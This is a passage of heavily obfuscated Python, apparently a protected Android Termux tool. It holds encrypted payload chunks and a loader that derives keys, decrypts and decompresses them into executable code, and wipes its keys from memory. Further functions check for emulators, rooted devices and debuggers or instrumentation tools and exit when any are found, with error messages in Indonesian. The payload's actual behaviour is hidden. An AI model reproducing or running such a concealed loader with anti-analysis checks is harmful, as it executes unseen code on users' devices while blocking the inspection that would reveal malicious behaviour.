'M?EA30$WBcA~R0+;Ybm;C?<<W@H%vfH>IDfirB3Uv2c%G*T03@FiF$m^o*Q(e`OlMnT)xTnr', 'MB#f_no|shFdeE$-*Z#@=Gu9;h97iHuOoeEh21@uHO5=iYgrHr_zFsAnKX=&{6ND#RFD%9V$', 'SoS%eM%SNbzdl%tLwP<J9eVUYheCm74>LQ;eXAm5!|jjQ=k*M!BDg~)$c`ipH}N^os8Uy8A=', '(@QOSZzzV8a;4^x9M1HZPYhalG%E4gOGIjISx$2j8$`xzfa#VA(qkJ40}NdiPLqYOAxENrYH', 'e%bR64)c&L))qg5bKcZy%<_8lGNzy3ilWTix2f*C&^M7zXT2RZTXvJQ+ToIu;*q95(Cxh1aF', 'Wd@(@7Vp4#2qECf8#jGBqmf3pPc)ecg1Ctnw=4Ub1sF$PZ+9&|d${P$hx#KWW~}5t!E??5l}', 'Q*f^ZiN$3VUwurA7vjCnckQm6T@lR`&=1eMnjDx-^u=E5pM%?WkL6>g69`!)jWbRpqH*3jWe', 'KHK2K_4teaUW$(>sco{TxhbAv$5HZOZubf`M<}-ZVyf(4&tF6)`}RZ0Lzbx1p!!ju!UgB^we', 'r_wh;}}{f-r>S+Nj7SQp1Vege$$+VC(^YtN%w@3Z=@yO}vw*z|r`NT&A9lP2D{xusy65qo<_', 'ZN1^w2B3gJkr3;WU_)#4WY2O=L@u))&B9`LF6Z&+H|`$^R79eRfW?qwtSY9FKU{$W6<#t_'], 'nonce': '1ff79202f0bad8fec57d7d7e1edcab57', 'mac': '3948fc4a67d812138d70af492b0e4459b95c22d42fabf66dc5c4f32fec45e481', 'salt': 'ecee45a2a0ed0045778909adb38d24d9', 'parent': 'e7c82999e7e7b3a0', 'nested': []}, '773f39515a106ee9': {'chunks': ['Xbk^Lb!_R&f^OEjXDxrx&W_%wg33;0M%Xw@Cr<r-6te`fqH`DFl~Io)<*ZxgCY0h5oUZQ6^W', 'eX3m|Oz_jbj4B^g0Mh*t9C^S4~Wmd*qpTjo!l+_Tw*P`QOJR%e<a`iu!4PzK$oBgo?V@1lId', 'Elfnp$TQnf9J6CIA10Ac}rIHnw0HX&BICJ^~Z;DbmzpYu%I1WGxO*eklUIM<+Pf&q+!+2GwO', 'kaS`YfaOJ#7Fl4aA7ui{*o%P>29F|^sshV4vRctE%D`<yr+boQ5bjL0tKW?Q1;viMVia6qW8', 'u`6xwNKNT(%5WJX>^um5ryC!T;-MILr45Pz`GPO!dKpD0E`1=CaMBmg6b8tGx^dj!W)D$33T', '_5z|4?Na|ays}YSWMCol4X;kgN@WB#Ap+JbO5!M6+!syMc`>G$M7*wFM?{2cT^&+w7ioR{WW', '<Op%`eW#JEnQ9AG&&kcrK5}U_xoXb=o~SrNOA$JfEp}%0lPSLrhN#(nGiie~enyd$jC|4Q@k', 'WEE2uZxySLp#6WVSwkx6mAjwC?g+^Q@3(Tj(G(FF3<xW%N)o?c^#dd=4b*~R>5X8NN=gHTRr', 'H=CbyWBNL6(^YU3s{K)72frVhY#kDXQ{S7AY>u#@N59hjnP$aBImp+`8=>=r@yGa8nbMj4z=', 'Wv3F^VKa7;4g-w)sukNE-XHORFNTCV&+LRc7GAS=lpz+8N$MAoQGv+AAN4LyA)^^v;422*!h', 'GVIGgHIXCx%dRsfFv7NF*eVzWO<etGex*17q!IKr*9}ir@}(LdU{awOld!$f=7KqmlZLyDi8', '}EObQbWI_To^Pyy0mTF2tlqjFX8D(r+Jqm`k(osIUV=)Dk06ve7|5)4jHwvXbj$PUeJAsXZ0', 'fbMA|W8gY68S?=pJD?jT@p$Xqh;~2fV;bQ@yDP>)1m=C>mm6uOrcqOfe4t89rVVo=%i$B)2-', 'I90m%nTmMh8ra$O7^{ljh6c+txqdTOczCg0?{u+NdpYRs-1<iT=#cW@}H9>`&A8<@d~78_kk', 'q_IenzpR#>z3!+tKUlWWzrvTk3rl0Y%iZ_Uo09oj3;b)b~VyWQ@@Y1(i)pssE6I2sNpv3AhN', 'i7BF-<{?a^u-^xJ>=EUs+0Xywc5N|K9F+%T$AO{Utx02)eEsl~t09XH;La=$K1pA265~S(|5', 'C{@S9oVF=6DAaSN#!)SS3;AxjUT~xE}yLrHMH_Cf>**mol?R0G@z!{h!hQRZO{1s76j%*x}^', '<h70-o2=^^a29=$Ik?`^3kOp((!80#^Y0Va>o9l_-OZ1ZzV|$j7qkk-cb0f5)G(FT*$RU=fK', '|<Ilr+W!A4h}&+)JQATj4JdhfOmvpC^0@f0l3<539;D&yZz_(;uc2wSyZ3{e8^(^Kpc2(EcY', 'Jx>LUK=IiJkv$T_lS*N#qj7?;vd4Mqt6n@=_~e~opl;$`Ik@UO&Oj&_P54Z`#^cFp!Ce>vtA', 'Ra=-&zp-|JXR#z4L#;c!O$f(4+OeTl3p#q$RN@vp={`XkBxx?0KKkNR)uv$T{s>4V_o^uN`w', '#|D7v}d|3B(Sbq(W_!P$PBk&Xx%mH{m2~go#`8FeT_CMl<zgPGAJw-%q(=Fb&=Z%RD`a=yBV', 'fpFh6|=QZc_h`x8=jUhYS38wv347gv85~4y23v?aA8eu)!;mh^v%<zmXmXIyEb5H#r5jE~nR', 'sCA$Cc?5_z#A6OCJFD(b`xR1H){loHxWK-Hp06_DiI-smg!-?ff|jG@w)H8--XzUGrRn1dcH', '#1<Ab?|JIAP$Jr%b)Tp($(5zpQcw+yC6o!B;eL7uHNz2w#>zHQjZqLm*S%m~9nby1YBqoz<P', '5E3O|@M6|6hK2K+a#Ef1|2en_FSTA)IkR&|TssvX|8UoT{DAobT9Hrlj10za=au_d'], 'nonce': '3cc035aa86a7bb1b1b8e43704dc4ed94', 'mac': 'c7ef9169f03830fe41c3d1f1e8805b4381c900fbd1c3674980751ed687abf520', 'salt': '974e7c5baeb514c2d0a195386fb863ce', 'parent': 'e7c82999e7e7b3a0', 'nested': []}, '6e75c280d61fe358': {'chunks': ['|8FW%<h_!9?dYOs!O!@*PG7!@Uc5$C<DH&}70b_V?mBr=npj%}%=eTySj#TZb1-I^@)%n_^J', 'v-sJY1i=C(?gUYh0h%w2hZ<)PVs(9AQxQg_;ePwD=O)Gl3V3C778`_uOf@tcXpv@xAb7$(3@', '-KN3oyQeGY^A~oJs%BMiZ<dq<#KRK)Q`G9uk*?X7L3^tJ7bas{<ZKnOk0)v}S08Nr8_8OFL!', '@|G+D(4O_'], 'nonce': 'f3aaa545f2043c1e96af49c69292f2e0', 'mac': '134689fcc7b72f904dd85a889ec8b8e92431e8da68dadad3d310e026602c532b', 'salt': 'a961e93d14f9677ff1ca45c64739a8e2', 'parent': 'e7c82999e7e7b3a0', 'nested': []}, '3756eb839f156435': {'chunks': ['=p%FWTYKBS(dGkY0+W)oA`t)tXoMLOjmp|bs_m;=`XSr({^Yxl8kDIVhd+Q8B3b4fp?89ldW', '5uLY)OLHBG&?XfWO@bW?{boN%Zw@&J0tMyF&2c0gJ(YG*BuBC;}2fBh2qcYYH%M&UD*FUFOj', 'iZi;BSP<T`RM)pRDf+>HTey8CJK~$4pAsU%2C2<Pko1P$U@2$QF$zh{g+l4Qu)<<{3i-p3O`', 'mDLlG3WJ3Z-*{NFTOgmtE4EMlUXhO?;h1MFfHdvHD!DD-4Bi{=S5CuEVpnps>e6-A)_+W%?;', '`~9E$~LN2P)jc4XCIXNY%Z6OBRSq^Nwj_&$q)Tz#yGAuB<Lye%OUHgP*fF;Ta$6+lVM^ElF1', '!-X-{W6S41K7jk?mUmsHDnY}?KX&4rU!{?LxzF#&=$D7|KYq^;H<=A#Wmi%gZ7nY?H;xh6Ni', '-2S;yuUxuO7HQH6N+;pyi37#yNt>f)4}5TjPy{R^k}Zb&9#QpUjHxM9cSxWvnXe#JMbA%S56', 'Bdy@Aw&wj54`kE1tLXBEL>4r<jTLtA+WRKOZ<p_@C3oto#fz8$0{*s;OE``F3k^O_%FzgOUm', 'qmc|H(95J@USRfG?f3Nuh#Bu&|^<-$T&~d{Yu|@@56$$SxC=BniFQR;2{vd-|@hJh2m^bnEo', 'm4<Jub9u<!EDx_I#9#WmWiW=u~<GkABqdwO3gG1_q_k5_4EaN4%bq-MU3Gybhb2{Z?bI?`E<', 'x?Z`y!ZCE#I8u_@7OBg8U7IW@zWlI>wl^+ms)Ra@skrP&4}{yYc4vF_hJwdD^!%DJi=)mMCf', 'J0g!VvEhTU2X8s)!+fR<oFgAU!M3l#Zik7GY}19He$2SJ8%$I;IF<)^tyak_rNIC7DY*EBzF', 'gKWt7do!-65FoO3{t=UM;jK3dm@s`E{C!gE+_`!ND(}L#>a!Fb}T&gP}OR1c9PWtmaGm3Ziw', 'rtoX^{P=|TeAioR~~jMkoN;{TsL;O)q6PGs27ULOT7~~!9%RWU<?$j#*LdkmzL>5FwV~tenp', 'jvyajQ#jUMB(MEo*QDtBCiaST3iX`A-?>d>$zu%;KJ4gl|$ur=_Ob2Gn-L}HFT3?%q0+E+tZ', 'SVK)WFje{)-pBfIpK;`Kz<j<eh2{|VlbycVUyzk}S2RGNnGd2pBv502x9sXD$N(Ymp=Q?k?`', 'glS1(l)$p$(oen2t1pH1%w<;@Rj5+6L9$f>Vczg!ucSErxOH#=s^9_UzgvWA5U_AxXSD@xJ|', 'LI!LgIM|pfa_rd=m^~AGY_5ZHoQR3VG1AVe+@V1hP$j9BUCFmRw8J#r*67Jqq-oL3n`>zR+h', '~&33ddu^=tskB}*5O1`UwSTW;-t6q8_&>jpU%m^KW%nUiz2CiM7BG1$4;nxk!W=3i_YLMmTi', 'X_;nCHW9;Kft5^Xv_78a`&P*zXVo1krmr%Zgu8$_Rt(L4kDKH58p+?f?$d<_0NtD>lc04M|L', 'RApU>7aD!J>m^msPi6UOAZ96ZS66h<^k?zd?^lxmiZb@(vO4Alkwl?{=`zgsKJ4#;FvA}Z*a', 'j}Uw<y-kx8F~JpZ*vm$N;sY8KOCD4QYq}SeJFu9cN}s4jBW_BG3=@u2;&WyKtz2Y7*gRjcaT', 'xcw=StwH+y@el0BSt(IAgaKTPYyZE+TvdwWmmvxl@E&!2H#qOCd@WRJRd_W%nTj(2=?CCk)I', '1v<SHe#{S*k|!hZal+2%M&}Jn%jhB29)byd06Vd)Jc6>!&&T<jha!aa3$?rkLP&jgI=Kd19~', '8!&aUfW%DTPeKOIMz`9av}+pxpAl|e}a1~*G4y;r>D{MfRqbZjHEjP8Py=dP>GI5&vi%x^(`', 'kOSoZ_nj39e1O<U|3~g|&p<KadZ@?iYFGx8Tr%P)Xs7HtEJ`4=0tm*$Z(#pVSnZ9B-*hsJ#~', '6S<nGpy)@+e1j6afYP%shmyy}k2kh&R#+N!|^U==kYW?!U8Pg8>HBjRXkaK^ZT66CNt_tQtQ', 'h5+#F~P8$cQH1eo2%u9KYaUm#hfiF8P_X-SLX|p^7ulc|4vw^ysqZnFMBU!Q0h+yFqDthUH;', 'q&7V)+Qm&4ZC6``k2R~*n^hw0IL0-`@R%4mkhesF!y#XMv)SHYC#378Xq-Zd54X*#E5Yf72~', 'v1U!mE2?+XwM+OmihKSB&MB;-9|M_4qoZ1lDEzIM6xr)og3O_#|Nm<GJpF`Zpm<;K6n;Wh#(', 'hcmu|$gJ6&2Xse)WPbCE=4ZwiP<dmJGc)1w)btj31#n_5$_!ZTn8L<I#QT3UWO|(<%F}7iYd', '=LVa6)u>aOXZnO^m&LT8cliEsd-^j!kgf|Cq-3UQ7brFXxB~{_h2L#lkknjLFn)@)XqdRq#u', '>gr~6$T?rhul`_g=9NE|%7XD(w|Eq%u*DZld4Y?6hA_~cmiU+PFlf5@i(``Y?+PwgFgFi8e>', 'Qzhg1|v_a9YhWhXl#(zmcUY8F)6+L8IG;s&SQq7GBh-Tu(Ju9T;M=o3YV8kC}p52&vSZhTc&', '4Hn!~P*c;RD0CM2S~eJW5WR<Er$f7hT51q5!0qTy`9D>50$pXN_{h3KY*7M|Zv&Jswm$)$R%', 'w03pF#QJVS=iM0!uWe)tzo{WkMU*9E7K8I`3kz5O!ROy-_ZLI?>9K5KanfqYom!E}+MrVyeZ', '{5)Zex?;$=Af)O)}1VlmZaWVZi{!d*&rAs3`B*r>zmdJ|p!ax{(W-SB2<t*bx99yS_b8umzn', '}%-wWFe^U=GWA?K;kGN%%>t~gI1;0V+E(Dyd7?RdE#RM;v>tX2&kA?Bv_zdjcX{~S1MAs`nf', 'MRB8m7ohx{eCm#bSr#ejW%R8T6k(VqAeTQYhwAD`UR{ylY49vQE0N+P*V(%zlT!WGkz|gfLn', 'Cu6@{eybCF4h41N(-l_+qbJ|-UVkZf+jf1DrC#58+@R~s1;Hut4(thD2st|kU=8eF1s=qpU}', '#E`c3;9mq>8Q%6orRq)>L1v^Z7%?v@gW;RRio7qh>q0g{`N2tQE1fFqW+Tk(O(5K56zx}B&2', 'u_w)#d&;%X2Ef#~08eko}Tk>-LYw0T^HV=0b4KQHwh{ibf>l0y2KfIlvGN-m^}vy2iO4uxb6', 'U?jD!{7rOV2XtcrHP*dSDSm$ci*Q>Z;W}On`xZT%5=wRh_UnL8Kz(T;SvN7f2i!Nqu2oRt7x', '*-;hJR0I+-ms>(?&dh32DfXk5;>d;(~*yp2^E?X&OOaqoq}%Q8t=E-j$M(+meGKk1KeH|DZK', 'ENzRd*dw@=vL3BX-hBhwgO=A}(JPsVT)S4T2vi8uPUdBtPN%Jal+LKj~qM=(UIb1o(OZSS^+', '3U299pCrPtzLF-9la@ihOM^ifF2=|K*~CEd+q1Y@<Ar(f0rQ!v$2%r^u+OS9X5KA1E|Q~6*3', 'R3#*i||=Sd#4nu8xZu6|MrXA?^XTjIM(jdvMH~*lDI`SGFyV8}T_J>G~ZpTDTms_agJy%$(C', 'iqn)Vl+GME!n7}*1|En}%B8G@&dD8pB#2uz`k%)=v$wg$YmJ6pH(y@^!boPUBIfv+f=Twm6s', '-5vqaja+7cI8yiTj%UHCglVL5uj7LmKkgwP;88w;ys!#i+!0mk7o=2U99vaZbzhzbT<UL'], 'nonce': '765e841cbeba301286f8ba8c95b87135', 'mac': '463810521793c14958a49d7b304692d23b7d5e143ddf930ced84e02c6881639b', 'salt': '9b6c74a2d03f863230c28c57a3bcba08', 'parent': 'e7c82999e7e7b3a0', 'nested': []}, 'e7c82999e7e7b3a0': {'chunks': ['K!$)jYNPB?<?dT4nJz=^rwSa-gUX$#&(lt3*dB6I<&Ix7nIh2QTSQh8#G`>)JVesGFV{}rU+', 'ov|8MGZ6YAvMt?QXD%pbm$OJ*L%_Ti>s4SRLtn^>FOZdPFgx2J@jv7)F>a>adLP-Mf)V$WrP', 'Y+D!7F+2N4I|H(V<6@BA{3Lw!a`8L?O>F16Zp|bRUo#oiSqZ4Ab<$?@ztQ@D{osdF(Nc(@;m', 'AF;{0KPN~5z@W~qNi<?fKsG0A2!aB+zIqeG434>%aXp~v6x){=ieb*AXbphtzE}hifM4NkeM', '?v^~J+TtKx+&77OiK_{h1L-=@7t;eWQ=4BU-^RSa^*OLwvEnGHi@jy-vCWUvg%PFWsLj?=6&', '-L<*WX%+D%CZ|fyIy34ry&^%X>80988uOju0TTd-W&!<sa2|CVH;Vk%MTWt+06%unp#n3pHY', '+!#CA=9^u%6?M3u>#o_sVPpq31nc31;JkGLgwIZ>~aIl$B0MrT7yVJS;e&(31d<_IEWjt_`F', 'wa?MHQ`qc>}z{MO9D|QD=7@AG5a*`Hq({;@LVTbzc(nFUo^rtIzw+}RzGKoWuzR*E`s&h37`', 'fQK5dCb#x0%$pK{;++rozPG%-3}m@OO$}a^!yylI4=(k@_vl~MqvFr3Nv$j2enMPtxD0n8ow', 'KdZdYXQ3@*J}xOuUL6#BOT`*}_=oyimqjKl95d?FYk?{TL?FshBgTcHA!!Q3K-?BDoIzAfpJ', '1Cj>H_HE&rv-Vipp{nx<^Ufq=MXr)u=a5UE|12v)xaE);ih7DlO|(bHrLQ`3P<bcfxISNOJ8', '*!w6+@xzz+!^y%5)5R&t7&S+xIydpZAHKK}JY=ItG=2A0waA$={GNqr&C5mwZw&@>~mlMG`#', '3+(?0`vUtlSv1Upb*J|ph`OA3ilu^|G8Tqvg=p%)PSX))PSyEm<=O1r)?Rhv@Yi@zx+MLB#w', 'iL@#SZRf(|4TKrs{joGWc2BpoBVr^P&+Au%BgqO*5_yL|7c>8)4!HSlU;b&ue%Qw91i=NXXl', 'L=Zeo0q25A~L(v?#{U51>|m~i(@$`~oPd}ag->*Rx^BB_!^we+h~o5mN9P!@pq0i<AxJHaL4', 'Q{miXm3A1(y+q|#Gp7Sg8;&^^N1MFM^?l-*_J0+AqPbBiB;hq&3be%!qYaO)f%NZ1c{9Cs!P', '&qiS|BwNZv6Y^z9YwKl(YkeAK}T+lCb;Oe!<e-qvwXO1gt=j_mg9Htlr*K6=+g2rr>(5STy8', '<+=oNQw1J%U49~9PMu24-?2F{y=;k6xw2!f;Cqs3Idws0>8ZbOG0W)?C?^WxXmO7FJ;j5?ZB', 'Q6*$e7aKS=y`}GR*!(Z#N3RV5x??cRjRGZ#D)=nzJS;xRiNQXEo8GZr~{a$Ji!!Ef?Q+Er7U', '6Hlt99(NIMQRu3#V}E@t|bU$+FY@--|vlr*C4ZyA*6i1HzyYBRp@`OAXpG+HtTByN24j{@Pv', 'u8l?Q_6)F)C#8@#I_W|}%()o(FtFCnvh}9nQ5bVghAeld_1p`+%eNFPjZ!?=jEM6%#g?5aqH', '$ZM4a2kE@H6ECsj9)-`6A~PHFbp(Z>BWHNiBMNgs+8yD@*S=?_`Dk3uF*EYC}q>mY89p_ONb', 'mieJiZVAB61gV+F^<4MT?8AZ`xt`|&7(N~v9`uW4{fd3^curu5g?khbniyGrI)x~J?+m$@xt', '6+V!*jBAgtRR|x@}U0}1Vx{w{F`G=!_p!Mgx{VfJ){)w6<qm;DDF@{8TW}Xk~VQm+9Zd7{2!', 'fgCq3j$yIdM?QPkT`zQfG(ge@PH'], 'nonce': 'ba58754a3f2cf11bce2f654c31f78b7e', 'mac': '130733e5b60222032a724eab5f4952e0d13216e1669f482a04c6c44aae903f81', 'salt': '19e955ffa446501a2357063d41d25c48', 'parent': None, 'nested': ['f85ce66cedb64f6f', '302a0b3788bc0c67', 'f31cb327a26d56fc', '7fa23cbe5ddd835a', 'ceabc5cd454e0f58', '50fd4cf579bd9093', 'b6b9bbcc7d3c4f2c', '6d400ea0bcfbceb9', '2cc3766c38f9b335', 'dc87fd8e89a86efd', 'ad23c6cf080d588a', '30a665f3512486ba', '2395e9baad60c0b8', '773f39515a106ee9', '6e75c280d61fe358', '3756eb839f156435']}, 'e3f42a6d70dd97af': {'chunks': ['z!$}R$+3rz{Cq?OQX@2XM;9sFf)q3Y#h_QSLe!@?fCG&*5>T!&1iJ0Bb=<`b!81hcQc_$3VR', 'EeBG0?1^0HP*~$ZJL2eW7IlXGXl}FY_aAc6}Z24e6)>mYN)^)h1PfycKp>g@HNlz138_p&nC', 'HXPg!N=)W{pYUH^KK2SkA7@R+?$;l&sa}@9-QdHdS@gJ2TkJUm>)vYs0UECEH+c1{O?tg$h-', 'ARmISDR36_~rLTE`D2ZN!JlPLx*hK!K5c2L~ojc-B%*UZ0IG5^JKfoynR10O+oh9l%QQ3UcW', 'S(l-`;Ji1<Q=yw1{Zv!b_F+=kc$FYAcUB4a}0I`1R3-HLazx)g3};<?ZaegLRo!{mvyBv+D{', 'kG`A!`uq9PC!H-W0?SVxkjmFMV9+As20#zZBsVuhDMyFSSW=g%Mp~&jC2XQl925=>*CGYwa%', 'l6g6iY~wxHE2JSGO+7<O)pS5<C4A@K|V0pMOs6v2{LdBwo90E0Zvj&FsU80P#ZcIsp={u1c7', 'zEI*YZg93xI3p9N)Vx9$w&fi!or_IPd+KguauAI@44C9Yp0BRUXO^#0w%7F7H+vg;drnjIy`', 'Tb6~aD9xHI%lCa>P)!c8w<d=L8uZt{6|vnC~3*{`{UH6J8y4acBpnFKGe|G&5nS$-RItqUB=', 'Ngm)lLj(C^7{JGy4es2`O#fSt`d'], 'nonce': 'ad26e27469c0f406231e5cdfa48fe592', 'mac': 'fa942d430a6a96f291381ec553cdb1e9741be417af3aacda4962183461bcef9e', 'salt': '2e38173a5c023ca33619b6b394d00fd5'}}
 _s=_sl_db.get(_sid)
 if _s is None:
  if _os.environ.get("OBF_DEBUG","0")=="1": print(_naonbang22('dc373b49e06dff8c80db38e269413b1de6185e6fdc5ec7c1a6dc36f865153610e61e536fdc4bcf8cb7d230e42851330aee49'), _sid)
  _sys.exit(4)
 _salt=bytes.fromhex(_s["salt"])
 _sk=_hm.new(bytes(_driftkey25),_salt+_sid.encode(),_hl.sha256).digest()
 _ct=_b64.b85decode("".join(_s["chunks"]))
 _raw=_cobaajadulu17(_ct,_sk,bytes.fromhex(_s["nonce"]),_s["mac"],_sid.encode())
 _skb=bytearray(_sk)
 try:
  import ctypes as _cw;_cw.memset((_cw.c_char*len(_skb)).from_buffer(_skb),0,len(_skb))
 except:pass
 del _sk,_ct,_skb;_gc.collect()
 _comp=bytearray(_lx.decompress(_raw))
 _co,_=(_layerthree52)(bytearray(_comp),4)
 try:
  import ctypes as _cw2;_cw2.memset((_cw2.c_char*len(_comp)).from_buffer(_comp),0,len(_comp))
 except:
  for _p in [0xFF,0x00,0xAA,0x55]:
   for _i in range(len(_comp)):_comp[_i]=_p
 del _comp;_gc.collect()
 return _co
if _os.environ.get("OBF_DEBUG","0")=="1": print(_naonbang22('dc373c4ce80af99ffc8e0ab60a7d173acc233142fb7e988c90c52ee63d5a721ce9141765d00a848ca0db38e269513b0af7120a68dd4fd08cb7d231ff2750365965f3ea2bfa61'))
def _layerone83():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_naonbang22('dc373b49e06dff8c90df32f5225c3c1ea7271b79d85fda82fd99'))
 _sc=0
 _tp=[_naonbang22('a8171f7fd405c6cda7d678f526587c0de201137ecd'),_naonbang22('a8171f7fd405c6cda7d678f526587c0de201137ecd05c4c5bfd224b93c4620'),_naonbang22('a8171f7fd405c6cda7d678f526587c0de201137ecd05c4c5bfd224b93c462056e51a1024c553d6c4bcd964')]
 any(_os.path.exists(_p) for _p in _tp) and (_sc:=_sc+3)
 try:
  _r=_sp.run(["getprop","ro.product.manufacturer"],capture_output=True,text=True,timeout=2)
  _r.returncode==0 and _r.stdout.strip() and (_sc:=_sc+1)
 except:pass
 try:
  _naonbang22('e41c1325c14fd0c1a6cf') in (_os.environ.get("PREFIX","") or "") and (_sc:=_sc+2)
 except:pass
 try:
  _uid=_os.getuid()
  10000<=_uid<=19999 and (_sc:=_sc+2)
 except:pass
 try:
  _ctx=""
  try:
   with open("/proc/self/attr/current") as _f: _ctx=_f.read().strip().lower()
  except:
   _r=_sp.run(["id","-Z"],capture_output=True,text=True,timeout=2)
   _ctx=_r.stdout.strip().lower()
  any(_c in _ctx for _c in [_hexdrifter45('9235b42f40f5a7c704ed34837d'),_hexdrifter45('9737a12953e9a1cf3fd32583'),_hexdrifter45('862bb0024fffb4cd14d7')]) and (_sc:=_sc+2)
 except:pass
 if _DEBUG: print(_naonbang22('dc373b49e06dff8c87d225fb3c4d720ae41c0c6e8f'), _sc)
 _sc<4 and (print('[ ERROR ] Aplikasi ini hanya bisa dijalankan di Termux (Android).'),_sys.exit(1))
 if _DEBUG: print(_naonbang22('dc373b49e06dff8c87d225fb3c4d6859c838'))
def _rawpayload51():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_naonbang22('dc373b49e06dff8c90df32f5225c3c1ea736137ed94bd6c3a19979b8'))
 _sc=0
 _ep=[_naonbang22('a8171b7d9a59cdcfb8d223b938503f0cd803177bd0'),_naonbang22('a8171b7d9a4dcdc0b7d13ee5216a2210f716'),_naonbang22('a8171b7d9a5cc0c3abd022f33a41')]
 any(_os.path.exists(_p) for _p in _ep) and (_sc:=_sc+3)
 try:
  _r=_sp.run(["getprop",_hexdrifter45('9534ee3650f4bdc70c9c249660a8')],capture_output=True,text=True,timeout=2)
  "1" in _r.stdout and (_sc:=_sc+3)
 except:pass
 try:
  _r=_sp.run(["cat","/proc/cpuinfo"],capture_output=True,text=True,timeout=2)
  any(_e in _r.stdout.lower() for _e in [_hexdrifter45('8034ac3953efa0ca'),_hexdrifter45('953aae3e5df3')]) and (_sc:=_sc+3)
 except:pass
 if _DEBUG: print(_naonbang22('dc373b49e06dff8c96da22fa28413d0ba7001d64c74f98'), _sc)
 _sc>=5 and (print('[ ERROR ] Emulator terdeteksi. Akses ditolak.'),_sys.exit(1))
 if _DEBUG: print(_naonbang22('dc373b49e06dff8c96da22fa28413d0bbd533140'))
def _nggaktembus93():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_naonbang22('dc373b49e06dff8c90df32f5225c3c1ea7211164c1048c82'))
 _sc=0
 _su=[_naonbang22('a8000778c14fcf83b1de39b93a40'),_naonbang22('a8000778c14fcf83abd53ef8664627'),_naonbang22('a8001c62db05d1d9'),_naonbang22('a8000b24d743cc83a0c2')]
 _mg=[_naonbang22('a8171f7fd405c3c8b1983af72e5c2112'),_naonbang22('a8171f7fd405c3c8b1983ce53c'),_naonbang22('a8171f7fd405c3c8b19836e6'),_naonbang22('a8171f7fd405c3c8b1983af92d403e1cf4')]
 any(_os.path.exists(_p) for _p in _su) and (_sc:=_sc+2)
 any(_os.path.exists(_p) for _p in _mg) and (_sc:=_sc+2)
 try:
  _r=_sp.run(["su","-c","id"],capture_output=True,text=True,timeout=3)
  "uid=0" in _r.stdout and (_sc:=_sc+3)
 except:pass
 try:
  _r=_sp.run(["getprop",_hexdrifter45('9534ee3f40efbfc64ec634947e')],capture_output=True,text=True,timeout=2)
  _hexdrifter45('933eb32918edb6db13') in _r.stdout.lower() and (_sc:=_sc+1)
 except:pass
 try:
  _r=_sp.run(["ps","-A"],capture_output=True,text=True,timeout=2)
  _pout=_r.stdout.lower()
  any(_m in _pout for _m in [_hexdrifter45('8a3aa73446edb7'),_hexdrifter45('8c28b539'),_hexdrifter45('9d22a73446ed')]) and (_sc:=_sc+2)
 except:pass
 try:
  _r=_sp.run(["getprop",_hexdrifter45('9534ee3f5ae9a78c16d7279a6bb40baf8534af2946f2b2d605')],capture_output=True,text=True,timeout=2)
  _vb=_r.stdout.strip().lower()
  _vb and _vb!=_hexdrifter45('8029a5385b') and (_sc:=_sc+2)
 except:pass
 if _DEBUG: print(_naonbang22('dc373b49e06dff8c81d838e269463116f51644'), _sc)
 _sc>=4 and (print('[ ERROR ] Perangkat ter-root terdeteksi. Akses ditolak.'),_sys.exit(1))
 if _DEBUG: print(_naonbang22('dc373b49e06dff8c81d838e273151d32'))
def _blackmirror61():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_naonbang22('dc373b49e06dff8c90df32f5225c3c1ea7350c62d14b8deb97f578c53d47331ae25d5025'))
 _sc=0
 try:
  _r=_sp.run(["ps","aux"],capture_output=True,text=True,timeout=2)
  _bad=[_coreshift44('83a771f3a4'),_coreshift44('82b17a'),_coreshift44('96a16af6a6da'),_coreshift44('89a16af6a6da'),_coreshift44('8ab772f2a6cb17e126'),"lldb","r2"]
  any(_b in _r.stdout.lower() for _b in _bad) and (_sc:=_sc+5)
 except:pass
 try:
  _r=_sp.run(["cat","/proc/self/status"],capture_output=True,text=True,timeout=2)
  for _ln in _r.stdout.splitlines():
   if _coreshift44('b1a779f4a0cd2ee72c') in _ln:
    int(_ln.split(":")[-1].strip())!=0 and (_sc:=_sc+5)
 except:pass
 try:
  _r=_sp.run(["cat","/proc/self/maps"],capture_output=True,text=True,timeout=2)
  _coreshift44('83a771f3a4') in _r.stdout.lower() and (_sc:=_sc+5)
 except:pass
 try:
  for _fd in _os.listdir("/proc/self/fd"):
   try:_coreshift44('83a771f3a4') in _os.readlink(f"/proc/self/fd/{_fd}").lower() and (_sc:=_sc+5)
   except:pass
 except:pass
 if _DEBUG: print(_naonbang22('dc373b49e06dff8c95c53ef22815211ae8011b31'), _sc)
 _sc>=5 and (print('[ ERROR ] Debugger terdeteksi. Akses ditolak.'),_sys.exit(2))
 if _DEBUG: print(_naonbang22('dc373b49e06dff8c95c53ef2280f7236cc'))
if _os.environ.get("OBF_DEBUG","0")=="1": print(_naonbang22('dc373c4ce80af998fc8e0ab60a7d173acc233142fb7e988c98d22ef521543b17a7011b68da44d1d8a1c234e2205a3c5965f3ea2be67ee3fe87'))
_phantomvault39()
_vaultshift76()
_zdecode77()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_naonbang22('dc373c4ce80af999fc8e0ab60a7d173acc233142fb7e988c9ad923f32e473b0dfe531d63d049c9dff3c116b93f777d0fc4539c8b210aede7'))
if _os.environ.get("OBF_DEBUG","0")=="1": print(_naonbang22('dc373c4ce80af99afc8e0ab60a7d173acc233142fb7e988c96d921b62a5d371aec53257fd058cfd9abea7774c9a1722ad3322c5f'))
_layerone83()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_naonbang22('dc373c4ce80af99afc8e0ab60a7d173acc233142fb7e988c96d921b62a5d371aec53256dc743c6cd8e97b516dd15012dc6212a'))
_blackmirror61()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_naonbang22('dc373c4ce80af99afc8e0ab60a7d173acc233142fb7e988c96d921b62a5d371aec532579da45d6f1f355d70269660638d527'))
_nggaktembus93()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_naonbang22('dc373c4ce80af99afc8e0ab60a7d173acc233142fb7e988c96d921b62a5d371aec53256ed85fcecda7d825cb69d7d2eda7202a4ae77e'))
_rawpayload51()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_naonbang22('dc373c4ce80af99afc8e0ab60a7d173acc233142fb7e988c92db3bb62c5b2459e41b1b68de59824e532377d902'))
def _coreshield95(_ns):
